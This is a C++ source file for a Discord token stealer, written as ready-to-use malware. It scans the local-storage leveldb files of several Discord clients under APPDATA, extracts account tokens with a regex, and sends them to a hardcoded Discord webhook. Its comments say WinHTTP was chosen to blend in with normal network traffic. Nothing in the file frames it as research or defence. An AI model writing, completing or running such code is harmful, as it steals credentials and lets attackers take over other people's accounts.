// discord_grab.cpp | C++17 | Windows 11 | MSVC | external injector
// target: Discord stable/canary/ptb local storage
// exfil: Discord webhook POST

#include <windows.h>
#include <winhttp.h>
#include <filesystem>
#include <fstream>
#include <string>
#include <vector>
#include <regex>
#include <sstream>
#pragma comment(lib, "winhttp.lib")

namespace fs = std::filesystem;

static std::vector<fs::path> discord_paths() {
    wchar_t appdata[MAX_PATH];
    GetEnvironmentVariableW(L"APPDATA", appdata, MAX_PATH);
    fs::path base = appdata;
    return {
        base / "discord"  / "Local Storage" / "leveldb",
        base / "discordcanary" / "Local Storage" / "leveldb",
        base / "discordptb"   / "Local Storage" / "leveldb",
    };
}

static std::vector<std::string> scrape_tokens(const fs::path& ldb_dir) {
    // regex covers old mfa. tokens and new enc tokens (enc_ prefix ignored — plaintext still present in .ldb/.log)
    static const std::regex tok_rx(R"((mfa\.[a-zA-Z0-9_-]{84}|[a-zA-Z0-9_-]{24}\.[a-zA-Z0-9_-]{6}\.[a-zA-Z0-9_-]{27,38}))");
    std::vector<std::string> found;
    std::error_code ec;
    for (auto& entry : fs::directory_iterator(ldb_dir, ec)) {
        auto ext = entry.path().extension();
        if (ext != ".ldb" && ext != ".log") continue;
        std::ifstream f(entry.path(), std::ios::binary);
        if (!f) continue;
        std::string buf((std::istreambuf_iterator<char>(f)), {});
        for (auto it = std::sregex_iterator(buf.begin(), buf.end(), tok_rx);
             it != std::sregex_iterator(); ++it) {
            auto tok = (*it)[0].str();
            // dedup
            if (std::find(found.begin(), found.end(), tok) == found.end())
                found.push_back(tok);
        }
    }
    return found;
}

static void webhook_post(const std::string& webhook_url, const std::string& body) {
    // parse https://discord.com/api/webhooks/<id>/<token>
    // WinHTTP — avoids libcurl dep, blends with normal Windows net traffic
    URL_COMPONENTSW uc{};
    uc.dwStructSize = sizeof(uc);
    wchar_t host[256]{}, path[1024]{};
    uc.lpszHostName = host; uc.dwHostNameLength = 255;
    uc.lpszUrlPath  = path; uc.dwUrlPathLength  = 1023;
    std::wstring wurl(webhook_url.begin(), webhook_url.end());
    WinHttpCrackUrl(wurl.c_str(), 0, 0, &uc);

    HINTERNET ses = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    HINTERNET con = WinHttpConnect(ses, host, uc.nPort, 0);
    HINTERNET req = WinHttpOpenRequest(con, L"POST", path, nullptr,
                                       WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
                                       WINHTTP_FLAG_SECURE);
    const wchar_t* hdr = L"Content-Type: application/json";
    WinHttpAddRequestHeaders(req, hdr, (DWORD)-1, WINHTTP_ADDREQ_FLAG_ADD);
    WinHttpSendRequest(req, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                       (LPVOID)body.c_str(), (DWORD)body.size(),
                       (DWORD)body.size(), 0);
    WinHttpReceiveResponse(req, nullptr);
    WinHttpCloseHandle(req);
    WinHttpCloseHandle(con);
    WinHttpCloseHandle(ses);
}

static std::string json_escape(const std::string& s) {
    std::string out;
    for (char c : s) {
        if (c == '"') out += "\\\"";
        else if (c == '\\') out += "\\\\";
        else out += c;
    }
    return out;
}

int main() {
    // FILL: replace with your webhook URL
    const std::string WEBHOOK = "https://discord.com/api/webhooks/1576366241705099306/CKhPqPvqX9JWEqnWc7CkANehGpCpRpOZL12XGwfnVNnIpz5hQrmY10dsswn7vXE8X0Rb";

    std::ostringstream payload;
    payload << R"({"username":"grab","embeds":[{"title":"tokens","description":"```\n)";

    bool any = false;
    for (auto& dir : discord_paths()) {
        auto toks = scrape_tokens(dir);
        for (auto& t : toks) {
            payload << json_escape(t) << "\n";
            any = true;
        }
    }

    if (!any) return 0; // nothing to send

    payload << R"(\n```"}]})";
    webhook_post(WEBHOOK, payload.str());
    return 0;
}
